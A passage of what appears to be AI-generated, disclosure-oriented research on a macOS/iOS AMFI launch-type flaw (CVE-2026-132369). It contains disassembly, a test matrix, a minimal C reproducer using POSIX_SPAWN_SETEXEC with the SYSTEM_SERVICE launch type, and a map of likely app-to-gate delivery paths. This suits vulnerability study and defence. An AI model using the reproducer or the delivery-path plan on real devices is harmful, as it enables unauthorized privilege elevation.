`ds_pair.py`, `ds_refscan.py`; disassembly dumps `launchconstraint_272.txt`.
PoC: `amskiy/poc_amfi_132369.m`.


---

## AMFI_132369_MAC_VERIFY.md

# AMFI_132369_MAC_VERIFY.md — CVE-2026-132369 launch-type parent-trust gate, verified on this Mac

> AI-generated security research (same notice as AGENTS.md). Authorized research on the
> owner's own machine, coordinated disclosure. Every claim below is backed by a command,
> a disassembly, or a captured receipt; re-verify before trusting.

**Question:** is the AMFI launch-type authorization bug (CVE-2026-132369) observable on this
Mac, and what is the minimal reproducing setup?

**Answer:** **Yes, the bug is observable.** This Mac runs the **pre-fix** AMFI logic
(`LC_SOURCE_VERSION 1171.0.3`, the string `(parent changed: %d)`, no `(parent trusted? %d)`).
The gate allows `launch_type = SYSTEM_SERVICE (1)` for a **non-launchd requester** whenever that
requester's *parent* is launchd and unchanged. The minimal reproducer is a launchd-child process
calling `posix_spawn` with **`POSIX_SPAWN_SETEXEC`** + `posix_spawnattr_set_launch_type_np(attr, 1)`;
the exec'd image runs as a system-service process (`uid=501 ppid=1`) instead of being killed.

---

## 1. Environment

| Item | Value |
|---|---|
| OS | macOS **27.0** (Golden Gate), build **26A5368g** |
| Kernel | Darwin 27.0.0, `xnu-13432.0.5.501.1~2/RELEASE_ARM64_T8103` |
| AMFI kext | `com.apple.driver.AppleMobileFileIntegrity` loaded (CFBundleVersion 1.0.5) |
| AMFI `LC_SOURCE_VERSION` | **1171.0.3** |
| AMFI `LC_UUID` | `469806A9-FC89-30B4-BBBC-DEC0CB7E7E20` |
| AMFI cstring | `AMFI: Only launchd can set the system service launch type (parent changed: %d)` — **present** |
| AMFI cstring | `...(parent trusted? %d)` — **absent** (`grep -c` = 0) |

`sw_vers` → `ProductVersion 27.0`, `BuildVersion 26A5368g`; `uname -r` → `27.0.0`.

The AMFI binary is not on disk as a loose executable; it is in the boot kernel collection:

```
KC=/System/Volumes/Preboot/<bootUUID>/boot/<hash>/System/Library/Caches/com.apple.kernelcaches/kernelcache
ipsw kernel dec "$KC" -o kc_dec
ipsw kernel extract kc_dec/kernelcache.decompressed com.apple.driver.AppleMobileFileIntegrity -o amfi_mac
```

The extracted kext keeps its symbols (`nm`), which is how the gate was identified.

---

## 2. The gate as it exists on this Mac (pre-fix)

`nm` on the extracted kext gives the relevant symbols (kext vmaddrs):

| Symbol | vmaddr |
|---|---|
| `LaunchTypeSystemServicePolicy::launchTypeIsAllowed(SystemFacts&, ProcessAccessor&, ProcessAccessor&, LaunchConstraintError_t&)` | `0xfffffe00099cd1fc` |
| `ParentProcHasChanged(ProcessAccessor&, ProcessAccessor&)` | `0xfffffe00099c7924` |
| `ProcessAccessor::isInitProc()` | `0xfffffe00099ad96c` |
| `proc_check_launch_constraints` (exec-path hook) | `0xfffffe00099b96b4` |

`LaunchTypeSystemServicePolicy::launchTypeIsAllowed` (the Mac equivalent of the iOS
`0xfffffff0092486cc` function) is:

```
bl parentProcHasChanged(a2, a3)      ; w21
bl LaunchTypePolicy::appleInternalAllowed(...) ; if true -> allow
bl ProcessAccessor::isInitProc(a3)   ; w0
orn w8, w21, w0                     ; allow = isInitProc(a3) && !parentChanged(a2,a3)
tbz w8, #0, allow
```

with the helpers resolving to:

```
isInitProc:        ldr x0,[x0,#0x80] ; bl _proc_isinitproc
parentProcHasChanged: ldr x0,[a2,#0x80] ; bl _proc_orig_ppidversion
                      ldr x0,[a3,#0x80] ; bl _proc_pidversion
                      cmp ; cset ne
```

`proc_check_launch_constraints(p, pid1, pid2, ...)` builds the three accessors as
`ProcessAccessor(p)` (the exec'ing process, **a2**), `ProcessAccessor(pid1)` (**a3**, the
exec'ing process's **parent**), `ProcessAccessor(pid2)` (**a4**, the responsible pid). So:

```
macOS 27.0:  allow = appleInternalAllowed || ( proc_isinitproc(parent) && !parentChanged(child,parent) )
```

`parentChanged` = the child's **original** parent pidversion ≠ the **current** parent's pidversion.
The requester itself is never required to be launchd — only its *parent*.

On 27.3 (iOS disassembly, see `AMFI_132369.md`) this becomes
`allow = check2 || (parent_trusted(a2,a3,a4) && check3(a3))` with
`parent_trusted = (pred1(a2)||pred2(a2)||pred3(a2)) && !pid_diff(a3,a4)`.
The predicates moved **onto the child** (`a2`) and the parent must equal the responsible process.
This Mac has none of that.

---

## 3. Tools and exact commands

All test sources/binaries live in
`<workdir>/amfi_132369/`
(no repo files were modified except this report).

```
xcrun -sdk macosx clang -fobjc-arc -framework Foundation -framework IOKit \
  <repo>/amskiy/poc_amfi_132369.m -o amfi_poc
```

The matrix used three small drivers built from the PoC's helpers: `amfi_matrix <target> <lt> [args]`
(normal `posix_spawn`), `amfi_setexec <target> <lt> [args]` (adds `POSIX_SPAWN_SETEXEC`),
`amfi_orphan <target> <lt> [args]` (fork, the parent exits, the child is reparented to launchd, then
SETEXEC). Everything is driven through `launchctl submit` so the driver's parent is launchd:

```
launchctl submit -l com.ds.B -o /dev/null -e /dev/null -- ./amfi_setexec /bin/sh 1 -c 'echo RAN uid=$(id -u) ppid=$PPID > m_B'
launchctl list com.ds.B | grep LastExitStatus     # 0 = ran, 9 = SIGKILL, 19712 = exit 77
launchctl remove com.ds.B
```

The consolidated run is `run_matrix.sh` (output in `matrix_output.txt`).

---

## 4. Observed matrix (this Mac)

`LastExitStatus` is the raw wait status: `0` = exited 0, `9` = killed by SIGKILL (AMFI
`CS_KILLED`), `19712` = exited 77. "marker" = the target's own output file, proof it executed.

| # | target | launch type | requester's parent | result |
|---|---|---|---|---|
| A | `/bin/sh` | 0 NONE | launchd | **ran** (`status=0`, marker RAN) |
| B | `/bin/sh` | **1 SYSTEM_SERVICE** | launchd | **ran** (`status=0`, marker `RAN uid=501 ppid=1`) |
| C | `/usr/sbin/cfprefsd` | **1 SYSTEM_SERVICE** | launchd | **ran** (live pid, `ps`: `uid 501 ppid 1 /usr/sbin/cfprefsd`) |
| D | `/usr/libexec/opendirectoryd` | **1 SYSTEM_SERVICE** | launchd | **ran**, exited 77 (`status=19712`) |
| E | own ad-hoc binary `amfi_marker` | 1 SYSTEM_SERVICE | launchd | killed (`status=9`) — target has no platform/LWCR signature |
| F | `/bin/sh` | 2 SYSDIAGNOSE | launchd | killed (`status=9`) |
| G | `/bin/sh` | 3 APPLICATION | launchd | ran (`status=0`, marker RAN) |
| H | `/bin/sh` (non-SETEXEC spawn) | 1 SYSTEM_SERVICE | launchd child | **killed** (`CS_KILLED`, no marker) |
| I | `/bin/sh` | 0 NONE | zsh | ran (exit 0, marker RAN) |
| J | `/bin/sh` | 1 SYSTEM_SERVICE | zsh | **killed** (SIGKILL, exit 137, no marker) |
| K | `/bin/sh` (reparented orphan, ppid=launchd) | 1 SYSTEM_SERVICE | launchd, but original parent dead | **killed** (no marker) |

CS flags observed on refused children (from the PoC `csops` receipt), e.g. `/bin/sh` lt=1:
`0x27011b11 = CS_VALID|CS_HARD|CS_RESTRICT|CS_KILLED|CS_PLATFORM_BINARY|CS_SIGNED`.
The lt=0 control child: `0x26011b11` (same, without `CS_KILLED`).

---

## 5. Interpretation

- **A/B/G** show the vulnerable allow: a process that is merely a **child of launchd** obtains
  SYSTEM_SERVICE (and APPLICATION) launch type. The requester is not launchd.
- **H** shows why `SETEXEC` matters: a normal `posix_spawn` creates a child whose parent is the
  spawner (not init), so it is denied. `POSIX_SPAWN_SETEXEC` execs *in the caller*, keeping the
  caller's launchd parent, which is exactly what the gate inspects.
- **J** shows the `isInitProc` half: a non-launchd parent is denied.
- **K** shows the `!parentChanged` half: a reparented child (current parent launchd, original
  parent dead) is denied even though its current parent is init. Both predicates are live and
  behave exactly as the disassembly predicts.
- **E/F** are the target-side constraint, not the parent gate: an ad-hoc unsigned target and the
  SYSDIAGNOSE type are rejected regardless. `/bin/sh` (platform) and real daemons pass.

This is **pre-fix behavior**: the build contains the `(parent changed: %d)` gate, and the observed
truth table matches it exactly. The 27.3 fix (per `AMFI_132369.md`) moves trust onto the child
and requires parent == responsible, which this build does not do. We cannot execute 27.3 on this
Mac (it runs 27.0), so the fixed-side denial is established by disassembly, not by a live A/B.

---

## 6. Minimal reproducing setup

1. Run any process whose parent is launchd (a LaunchAgent, or an app launched by LaunchServices).
2. From it:
   ```c
   posix_spawnattr_t attr; posix_spawnattr_init(&attr);
   posix_spawnattr_setflags(&attr, POSIX_SPAWN_SETEXEC);       // exec in place, parent stays launchd
   posix_spawnattr_set_launch_type_np(&attr, 1);               // SYSTEM_SERVICE
   posix_spawn(NULL, "/bin/sh", NULL, &attr, argv, environ);   // argv e.g. {"-c", "id"}
   ```
3. On this Mac the image runs as a system-service process (`uid=501 ppid=1`). With a non-launchd
   parent, or after reparenting, the same call is killed (`CS_KILLED`).

The simplest local driver is `./amfi_setexec /bin/sh 1 -c 'id'` submitted as a launchd job
(`launchctl submit ...`).

---

## 7. Limits

- The Mac AMFI is `1171.0.3`, a different build number from the iOS `1171.40.9`/`1171.60.2`
  analyzed in `AMFI_132369.md`, but the same vulnerable gate and the same `__Z...` structure.
- No 27.3 macOS build was available, so the fixed side is from disassembly only.
- The three 27.3 child-trust predicates are kernel imports not recoverable from the kext; which
  exact children they reject cannot be settled on this machine.
- `SETEXEC` is a public `posix_spawn` flag; no private API is needed for the reproducer.

## 8. Artifacts (session-local, not in the repo)

`amfi_poc`, `amfi_matrix(.m)`, `amfi_setexec(.m)`, `amfi_orphan(.m)`, `amfi_marker(.c)`,
`run_matrix.sh`, `matrix_output.txt`, `amfi_mac/` (extracted kext), `amfi_mac_text.asm`
(llvm-objdump), `kc_dec/`, `amfi_observe(.m)` (pid-state dumper), `state_*.log`,
`inh_*.log` (inheritance), `reexec.txt`.

---

## 9. What the process gets (follow-up audit)

> Follow-up to §1–8: with the primitive confirmed, measure precisely what the
> SYSTEM_SERVICE process obtains. All work is in
> `<workdir>/amfi_132369/`; this file is
> the only repo change.

### 9.1 Method

`amfi_observe <pid> [label]` (C/ObjC, no repo changes) dumps for an arbitrary same-uid pid:
`proc_pidpath`, `proc_pidinfo(PROC_PIDTBSDINFO)` (uid/gid/ppid/comm), `csops(CS_OPS_STATUS)`
with decoded flags, `csops(CS_OPS_TEAMID)`, `csops(CS_OPS_ENTITLEMENTS_BLOB)` decoded as a
plist, and `sandbox_check(pid, …)` via `dlsym` (`SANDBOX_FILTER_NONE` plus a file-read and a
network-outbound probe). It is run as a child of the launched `/bin/sh` but queries the shell's
pid (`$$`), so the dump is of the SYSTEM_SERVICE process itself:

```
launchctl submit -l com.ds.state.1 -o state_1.log -e /dev/null -- \
  ./amfi_setexec /bin/sh 1 -c 'id; echo pid=$$ ppid=$PPID; ps -o pid,ppid,uid,gid,flags,comm -p $$; ./amfi_observe $$ sh-lt1; sleep 2'
cat state_1.log
```

`amfi_setexec <target> <lt>` = `posix_spawn` with `POSIX_SPAWN_SETEXEC` +
`posix_spawnattr_set_launch_type_np(attr, lt)`; `launchctl submit` makes its parent launchd.

### 9.2 Marker dump: lt=0 vs lt=1 (`/bin/sh`)

| field | lt=0 (control) | lt=1 (SYSTEM_SERVICE) |
|---|---|---|
| uid / euid / gid / egid | 501 / 501 / 20 / 20 | 501 / 501 / 20 / 20 |
| groups | `staff,everyone,localaccounts,_appserverusr,admin,_appserveradm,sharepoint,…` | **identical** |
| pid / ppid | 3029 / **1** | 3042 / **1** |
| executable path | `/bin/bash` (comm `bash`) | `/bin/bash` (comm `bash`) |
| parent path | launchd (`ppid=1`) | launchd (`ppid=1`) |
| `csops(CS_OPS_STATUS)` | `0x26010b01` `CS_VALID\|CS_HARD\|CS_RESTRICT\|CS_PLATFORM_BINARY\|CS_SIGNED` | **identical** |
| `csops(CS_OPS_TEAMID)` | ENOENT (no team id) | **identical** |
| entitlements blob | `magic=0x0 len=0` (empty) | **identical** |
| `sandbox_check(NONE)` | 0 (not sandboxed) | **identical** |
| sandbox file-read `/etc/passwd` / network-outbound | 0 / 0 | **identical** |
| `ps … flags` | `4004` | **identical** |

No field differs. The launch type is not exposed through `csops`, `proc_pidinfo` or `ps`.

### 9.3 What the launch type actually authorizes (exec table)

Same launchd parent, `SETEXEC`, `LastExitStatus` (0 = ran, 9 = SIGKILL by AMFI, 19712 = exit 77):

| target binary | lt=0 | lt=1 | note |
|---|---|---|---|
| `/bin/sh` | ran | ran | |
| `/usr/bin/logger` | ran | ran | |
| `/usr/libexec/opendirectoryd` | **killed (9)** | **ran (exit 77)** | requires SYSTEM_SERVICE |
| `/usr/sbin/cfprefsd` | **killed (9)** | **ran (live pid, uid 501)** | requires SYSTEM_SERVICE |
| `/bin/launchctl` | ran | **killed (9)** | its constraints forbid SYSTEM_SERVICE |
| own ad-hoc `amfi_marker` | — | killed (9) | no platform/LWCR signature |

So the launch type is **exclusive, not additive**: it unlocks binaries that demand SYSTEM_SERVICE
and locks out binaries that demand the normal launch type.

### 9.4 What a daemon gets when launched this way (`cfprefsd`, lt=1)

Observed with `amfi_observe` on the live pid (uid 501, ppid 1):

- `csops status = 0x26015b11` (`CS_VALID|CS_HARD|CS_RESTRICT|CS_PLATFORM_BINARY|CS_SIGNED`) — same
  as the launchd-managed `cfprefsd` (pid 204).
- Entitlements blob `magic=0xfade7171 len=1073`, decoded: `platform-application`,
  `com.apple.security.hardened-process(.checked-allocations)`,
  `com.apple.private.xpc.launchd.ios-system-session`,
  `com.apple.private.security.storage.preferences`,
  `seatbelt-profiles = (cfprefsd)`, `system-groups = (systemgroup.com.apple.cfpreferences.managed)`, …
  — **the binary's own entitlements**, identical to the launchd instance.
- `sandbox_check == 1` (**SANDBOXED**): the `cfprefsd` seatbelt profile is applied from the binary's
  entitlements, not from the (unsandboxed) launching job. `file-read /etc/passwd = 0` (allowed),
  `network-outbound = 1` (denied).
- The process runs as **uid 501**, not root: the daemon's code runs with its own entitlements and
  sandbox, but with the caller's credentials.

### 9.5 Inheritance

From a SYSTEM_SERVICE `/bin/sh` (parent lt=1) and a normal `/bin/sh` (parent lt=0), each runs the
same non-SETEXEC spawns:

| grandchild action | from lt=0 parent | from lt=1 parent |
|---|---|---|
| spawn `opendirectoryd`, lt=0 | killed | killed |
| spawn `opendirectoryd`, lt=1 | killed | killed |
| spawn `/bin/sh`, lt=1 | killed | killed |
| spawn `/bin/sh`, lt=0 | ran | ran |

**Nothing is inherited.** The launch type is a per-process, exec-time authorization; a child's
gate still sees its own parent (the shell), not launchd. Re-acquisition only works while the
process's own parent is launchd (a process can `exec` into a SETEXEC driver and re-request it),
which is re-acquisition, not persistence.

### 9.6 Restricted mach services

Could not be attributed to launch type:

- `/bin/launchctl print system/com.apple.logd` succeeds as uid 501 at **lt=0** (so that port is not
  restricted), and `launchctl` is **killed at lt=1** by its own launch constraints, so it cannot be
  used as a SYSTEM_SERVICE connector.
- The binaries that do run at lt=1 (`cfprefsd`, `opendirectoryd`) are sandboxed by their own
  profiles and expose no request interface we control; `logger` runs at both launch types.
- This axis remains **SHAPE** (attempted, not isolated).

### 9.7 Concrete capability differences (measured)

1. **PROVEN** — a non-launchd requester can exec binaries that require the system-service launch
   type: `opendirectoryd` and `cfprefsd` are killed at lt=0 and run at lt=1.
2. **PROVEN** — the grant is exclusive: `launchctl` runs at lt=0 and is killed at lt=1.
3. **PROVEN** — no credential or policy change: uid/gid/groups, `csops` flags, team id,
   entitlements and sandbox are byte-identical for `/bin/sh` at lt=0 vs lt=1; a daemon launched
   this way keeps its own entitlements/sandbox but stays uid 501.
4. **PROVEN** — no inheritance: children of the SYSTEM_SERVICE process get nothing.
5. **SHAPE** — whether a SYSTEM_SERVICE process can talk to a mach service that gates on launch
   type. Not isolated here (see 9.6).

**Summary:** CVE-2026-132369 gives a uid-501 process the SYSTEM_SERVICE launch type, and with it
exactly one measured capability: **the right to execute binaries whose launch constraints demand
that type** (and the loss of the normal launch type). It does **not** change uid, entitlements,
sandbox or CS flags, is not inherited, and is not re-acquirable except by a process whose parent is
launchd. The security value therefore lies in running a binary the system treats as a system
service under the caller's uid, not in any credential the launch type itself confers.


---

## AMFI_132369_REACH.md

# AMFI_132369_REACH.md — CVE-2026-132369 delivery-path map (app → AMFI launch-type gate)

> AI-generated security research (same notice as AGENTS.md). Authorized research on the
> owner's device and Apple's publicly-shipped firmware; coordinated disclosure; crash-oracle
> PoCs only. Every claim cites a checkable artifact (binary path, vmaddr, string, command).
> Confidence labels: **PROVEN** (instruction/byte level), **INFERRED** (structure/shape),
> **OPEN** (not resolved). Re-verify before trusting.

**Question.** How can a sandboxed iOS app actually reach the AMFI launch-type
authorization gate fixed by CVE-2026-132369 ("An app may be able to gain elevated
privileges", logic issue, iOS 27.3)?

**Companion.** `AMFI_132369.md` in this directory proves the fix itself
(`mac_proc_check_launch_constraints` launch-type handler, 27.2 vs 27.3). This file maps the
userspace side on **iOS 27.0 (24A435)**.

---

## 0. Verdict summary

| Item | Verdict |
|---|---|
| Userspace launch-type setters in the whole OS | **PROVEN: exactly three** — `/sbin/launchd`, `/usr/libexec/xpcproxy`, `/usr/libexec/sysdiagnosed` (rootfs scan) and zero in the dyld shared cache (4692 images) |
| App's own `posix_spawn` | **PROVEN negative** (owner's on-device test): sandbox returns EPERM before AMFI for every target/launch type |
| `_LaunchType` plist key as the lever | **PROVEN entitlement-gated**: values 1 and 3 need `com.apple.private.xpc.allowed-launch-types`; value 2 is always rejected. No shipping plist on 27.0 sets it |
| Who holds launch type 1 (`SYSTEM_SERVICE`)? | **PROVEN**: only `cryptexd` (entitlement `[1]`) and `launchd`'s hard-coded spawns. `runningboardd` holds `[3]` only |
| App-reachable XPC/Mach interface that leads to a system-service spawn | **INFERRED, top candidate**: app-embedded XPC service (or appex) spawned through `xpcproxy`; the service's parent stays launchd because `xpcproxy` execs in place, so a `POSIX_SPAWN_SETEXEC` spawn with launch type `SYSTEM_SERVICE` satisfies 27.0's `!parent_changed && parent(child)==init` allow rule |
| Sandbox gate on that path | **OPEN** (needs the on-device oracle from an XPC service; a plain app is denied) |
| Fully proven unprivileged app path | **NONE from static analysis.** No path was proven end-to-end on 27.0 |

---

## 1. Binaries, tools, method

- 27.0 rootfs (already extracted by the owner): `<firmware>/iPhone17,5_27.0_24A435_Restore/` → mounted read-only
  `/Volumes/Rave24A435.V59OS` (base SystemOS) and `/Volumes/Rave24A435.V59SystemCryptex` (System cryptex).
- 27.0 dyld shared cache: `<firmware>/24A435__iPhone17,5/dyld_shared_cache_arm64e*` (4692 images, 77 subcaches).
- 27.0 kernelcache: `<firmware>/24A435__iPhone17,5/kernelcache.release.iPhone17,5`.
- Tools: `zword 0.2.2` (`dyld-cache callers/strings/xrefs`, `callers`, `decompile`,
  `instructions-at`, `search-const`), `ipsw 3.1.748` (`kernel extract`, `dyld info`), `codesign`,
  `ripgrep`.

Searches run:

```
# every setter, whole OS
rg -l --binary posix_spawnattr_set_launch_type_np /Volumes/Rave24A435.V59OS     -> 3 files
zword dyld-cache <dsc> callers --image libsystem_kernel.dylib \
    --function 0x237f01ba4 --cross-image --max-images 4096                  -> 0 callers
# every posix_spawn caller
zword dyld-cache <dsc> callers --image libsystem_kernel.dylib \
    --function 0x237f03eb0 --cross-image --max-images 4096                  -> 39 + 7 callers
rg -l --binary posix_spawn /Volumes/Rave24A435.V59OS                            -> 48 files
```

`posix_spawnattr_set_launch_type_np` is at `0x237f01ba4` in `libsystem_kernel.dylib`
(0x237f03eb0 = `posix_spawn`, 0x237f040f4 = `__posix_spawn`).

---

## 2. The gate, restated for reach (27.0)

Carved kext: `ipsw kernel extract <27.0 kc> com.apple.driver.AppleMobileFileIntegrity` →
`__TEXT_EXEC` at `0xfffffff0091f53a0`.

- Gate function (SYSTEM_SERVICE handler): `0xfffffff00920bc78`.
  String `"AMFI: Only launchd can set the system service launch type (parent changed: %d)"`
  at `0xfffffff0076583fb`.
- Spawn-attr validator that calls it: `0xfffffff0092009a0`; the PAC-authenticated virtual
  call is at **`0xfffffff009200a2c`** (`movk x17,#0xf761,lsl#48; autda; ldr x8,[x16,#0x10]!;
  movk x16,#0x95db,lsl#48; blraa x8,x16`) — same data diversity `0xf761` and code diversity
  `0x95db` as the 27.2 receipt in `AMFI_132369.md`.
- 27.0 gate logic (**PROVEN** by decompile):
  ```
  v1 = parent_changed(x2, x3)      // 0xfffffff00920813c
  v2 = check2(x0, x1, x3)          // 0xfffffff0091f7690  -> literally returns 0
  if (v2 & 1) return 1;
  v3 = check3(x3)                  // 0xfffffff0091f6eec
  if (((v1 | ~v3) & 1) == 0) return 1;   // allow iff !parent_changed && check3
  deny -> log "(parent changed: %d)" + violation handler
  ```
  `check2` is a 3-instruction stub (`hint #0x22; mov w0,#0; ret`) in this build, so on 27.0 the
  launchd shortcut does not fire in this function: the allow decision is exactly
  `!parent_changed(x2,x3) && check3(x3)`.
- Argument semantics (**INFERRED**, consistent with the XNU tree at
  `<home>/Documents/xnu`, xnu-12377.1.9, plus the function shapes):
  `0xfffffff0092207f8/818` resolve to kernel helpers that behave like `proc_pid`, and
  `0xfffffff0092207c8` to `proc_isinitproc` (`bsd/kern/kern_proc.c:1942`), applied to
  `[proc + 0x80]`:
  ```
  parent_changed(x2,x3) = pid(x2->field80) != pid(x3->field80)
  check3(x3)            = isinit(x3->field80)          // "is this process a child of launchd?"
  ```
  In the shipping kernel `+0x80` behaves like the parent-proc pointer (the XNU tree I have puts
  `p_pptr` at `+0x10`, so the exact field number is version-specific; the *semantics* are
  supported by the `proc_isinitproc` shape match). The model that matches observed behavior:
  **allow a spawn when the spawner did not change process identity (SETEXEC) and the process's
  parent is launchd/init.**

27.3 replaced the second half with `parent_trusted(x2,x3,x4) = (pred1||pred2||pred3) &&
!pid_diff(x1,x2)` (`0xfffffff00927be60`, see `AMFI_132369.md` §2c), i.e. the "parent is init"
test was replaced by an explicit trust test on the parent plus a pid-equality test.

---

## 3. Who can set a launch type: the complete userspace set

### 3.1 `launchd` (`/sbin/launchd`, 27.0)  — PROVEN

Imports `_posix_spawnattr_set_launch_type_np` (import thunk `0x10005e074`). Four call sites
(`zword callers`):

| call site | launch type | context |
|---|---|---|
| `0x100014608` | `*(u8*)(job+0xc8)` | main job spawn-attr builder `sub_100014384`; the byte comes from the job description |
| `0x1000254b8` | hard-coded **1** | `xpcproxy` spawn (`sub_100024eb0`, target `"xpcproxy"` string `0x100069ea8`) |
| `0x100045270` | hard-coded **1** | "boot task" spawn (`sub_100044f10`, XPC dict keys `Program`, `ProgramArguments`, `CSIdentityOverride`) |
| `0x100045bd8` | hard-coded **1** | `/usr/libexec/devicerecoverytool` (`sub_100045b6c`) |

The plist lever is `_LaunchType` (key string `0x1000647c2`, registered in `sub_100008558`).
Its handler `sub_10000cd98` stores the value and validates it with `sub_1000033e4(job, 7)`:

```
case 7:                                  // 0x1000033e4
  v = job->_LaunchType;                  // job+0x3f0
  if (v == 0) return allow;
  if (v == 2) return deny;                // SYSDIAGNOSE is never allowed from a plist
  ent = entitlements_dict(job);           // sub_100042e28(job+0x18c, job+0x178)
  if (ent == NULL) return deny;
  return array_contains(ent["com.apple.private.xpc.allowed-launch-types"], v);
```

### 3.2 `xpcproxy` (`/usr/libexec/xpcproxy`)  — PROVEN

"Darwin Bootstrapper Trampoline". One call site (`0x100002294` in `sub_100001f20`):

```
posix_spawnattr_set_launch_type_np(&ctx->psattr, *(u8*)(job+0xc8));
```

i.e. the trampoline re-applies the job's launch type to the final service spawn. It then
merges the spawn constraints (`amfi_launch_constraint_set_spawnattr`), sandbox profile,
container, argv/env, and spawns with `posix_spawn`/`posix_spawnp`. The console-login helper in
the same binary sets `0x4040` flags (`POSIX_SPAWN_SETEXEC | POSIX_SPAWN_CLOEXEC_DEFAULT`), and
the trampoline design requires in-place exec so launchd keeps accounting for the service pid
(**INFERRED** for the service path itself; the flag constant is **PROVEN** for the console path
at `0x1000062a0`).

### 3.3 `sysdiagnosed` (`/usr/libexec/sysdiagnosed`)  — PROVEN

Call site `0x10003c7f0`: `amfi_launch_constraint_set_spawnattr(...); posix_spawnattr_set_launch_type_np(&attr, 2);`
This is the **SYSDIAGNOSE** launch type, whose AMFI handler is a different function ("only
sysdiagnose can set the sysdiagnose launch type"), unchanged in 27.3 (refactor only). Not this
CVE.

### 3.4 Complete?  — PROVEN for direct calls

- Rootfs: only those three binaries contain the import name.
- Dyld cache: 0 callers across all 4692 images.
- Caveat: a process could write the launch-type byte into a spawnattr buffer directly
  (`attr[0xa8]`, `posix_spawnattr_set_launch_type_np` is a one-store setter). No such code was
  found, but it cannot be excluded by symbol scanning alone.

---

## 4. Entitlement cross-check (27.0)

`codesign -d --entitlements -` on the rootfs binaries that carry the
`com.apple.private.xpc.allowed-launch-types` string:

| process | allowed launch types | note |
|---|---|---|
| `runningboardd` | `[3]` = APPLICATION | manages app/extension launches |
| `cryptexd` | `[1]` = SYSTEM_SERVICE | mounts cryptexes; imports `posix_spawn`; not app-reachable |
| `launchd` | none | trusted launcher, does not need it |
| `xpcproxy` | none | re-applies the job value |
| `sysdiagnosed` | none | sets type 2 programmatically |

No plist on the 27.0 rootfs contains `_LaunchType` (`rg` over the whole mounted volume), so in
shipping 27.0 the only SYSTEM_SERVICE spawns are launchd's own hard-coded ones.

---

## 5. App-reachable spawn surface (no launch type)

48 binaries in the whole OS import `posix_spawn` (list in the session artifact
`rootfs_posix_spawn_importers.txt`; 48 caller records in the dyld cache). The app-reachable or
app-adjacent ones include:

| binary | spawns via | app relation |
|---|---|---|
| `Foundation` `-[NSConcreteTask launchWithDictionary:error:]` | `posix_spawn` | any app can call `NSTask` (sandbox then denies) |
| `libsystem_c` `system`/`popen`/`posix_spawnp` | `posix_spawn` | any app |
| `StoreKitUISceneService.app`, `storekitd` | `posix_spawn` | StoreKit XPC reached by apps |
| `CoreMLOdie` `E5MLCompiler.xpc`, `CoreMLSegmenter.xpc`, `CostModelSegmenter.xpc` | `posix_spawn` | Core ML compilation XPC services |
| `ReportCrashService.xpc`, `ReportCrash` | `posix_spawn` | crash reporting |
| `gputoolsd`, `mediaanalysisd`, `backupd`, `debugserver`, `sysstatuscheck` | `posix_spawn` | daemons / developer services |

**None of them imports the launch-type setter**, so none can reach this AMFI gate with a
SYSTEM_SERVICE launch type. They are the app-reachable spawn surface, not the CVE surface.

---

## 6. Candidate delivery paths

| # | app-side call | service / intermediate | spawned target | what the app controls | status |
|---|---|---|---|---|---|
| P1 | `xpc_connection_create*` to an XPC service declared in the app bundle (or an app extension trigger) | launchd → `xpcproxy` (trampoline, parent stays launchd via in-place exec) | the app's own XPC-service binary (app code), which then calls `posix_spawn` with `POSIX_SPAWN_SETEXEC` and `launch_type = SYSTEM_SERVICE` | the service binary's code and thus the launch type; the parent relation comes from xpcproxy | **most plausible**; sandbox at the second spawn is OPEN |
| P2 | app declares `_LaunchType = 1` in an embedded XPCService/extension plist | launchd/`xpcproxy` | the app's service | plist value | **blocked** by `com.apple.private.xpc.allowed-launch-types` (app cannot hold it) |
| P3 | app sends to a system XPC service that spawns | any of the §5 daemons | helper tools | little; no launch type set | **does not reach the gate** |
| P4 | app triggers sysdiagnose | `sysdiagnosed` | sysdiagnose helpers with type 2 | nothing | **different gate**, unchanged in 27.3 |
| P5 | app talks to `launchd` boot-task endpoint | launchd | arbitrary `Program` with type 1 | program + args | **not app-reachable** (privileged launchd XPC; bootstrapper/root only) |
| P6 | app writes `attr[0xa8]` directly and spawns | itself | any | launch type | same sandbox denial as the plain spawn |

### Why P1 is the top candidate

1. On 27.0 the gate allows exactly `!parent_changed && parent(child)==init` (§2).
2. An app-embedded XPC service is spawned by launchd through `xpcproxy`; because `xpcproxy`
   execs in place, the service's parent remains launchd (`xpcproxy`'s own spawn by launchd is
   the only parent in the chain).
3. A `POSIX_SPAWN_SETEXEC` spawn from that service does not change process identity, so
   `parent_changed == 0`, and the child *is* the service whose parent is launchd, so
   `check3 == 1` → 27.0 allows `SYSTEM_SERVICE`.
4. 27.3 replaces the `parent==init` test with `parent_trusted`, which is exactly the kind of
   change that kills this path for untrusted app code while keeping launchd/XPC services
   working.

### The honest negative

- No unprivileged app path was **proven**. The decisive unresolved gate is the sandbox:
  the owner's device test proves a plain app's `posix_spawn` gets EPERM, and it is not known
  whether an app-embedded XPC service (or a given appex type) has `process-exec` in its
  sandbox profile. If it does not, P1 fails at the sandbox exactly like the plain app.
- The launch-type value for services without `_LaunchType` is 0, so xpcproxy itself only sets
  SYSTEM_SERVICE for launchd's trampoline spawn, not for the service payload; P1 requires the
  service to set the type on its own SETEXEC spawn.

---

## 7. Next oracle (on device, crash-oracle only)

1. Add an XPC service (or use an existing appex) to the CAL-K1 harness app; from inside it call
   `posix_spawnattr_init`, `posix_spawnattr_set_launch_type_np(attr, 1)`,
   `posix_spawnattr_setflags(attr, POSIX_SPAWN_SETEXEC)`, then `posix_spawn` of the harness
   payload binary.
2. Read the kernel log:
   - 27.0 receipt: no `AMFI: Only launchd can set the system service launch type` line (allow).
   - 27.3 receipt: the `(parent trusted? 0)` denial line.
   - sandbox receipt: `EPERM`/`Operation not permitted` with no AMFI line → P1 is dead at the
     sandbox, and the search moves to an appex class with a wider sandbox.

---

## 8. Evidence appendix

- AMFI 27.0 gate `0xfffffff00920bc78`; validator `0xfffffff0092009a0`; virtual call
  `0xfffffff009200a2c` (diversity `0x95db` / data `0xf761`); `parent_changed`
  `0xfffffff00920813c`; `check3` `0xfffffff0091f6eec`; `check2` `0xfffffff0091f7690`
  (`mov w0,#0; ret`); kernel helper shapes `0xfffffff00b0f5918` / `0xfffffff00b0f4418` /
  `0xfffffff00b0f685c` (the last matches `proc_isinitproc`).
- `launchd` call sites `0x100014608`, `0x1000254b8`, `0x100045270`, `0x100045bd8`;
  `_LaunchType` key `0x1000647c2`; validation `0x1000033e4` case 7; entitlement key
  `0x100060824`; `xpcproxy` target string `0x100069ea8`.
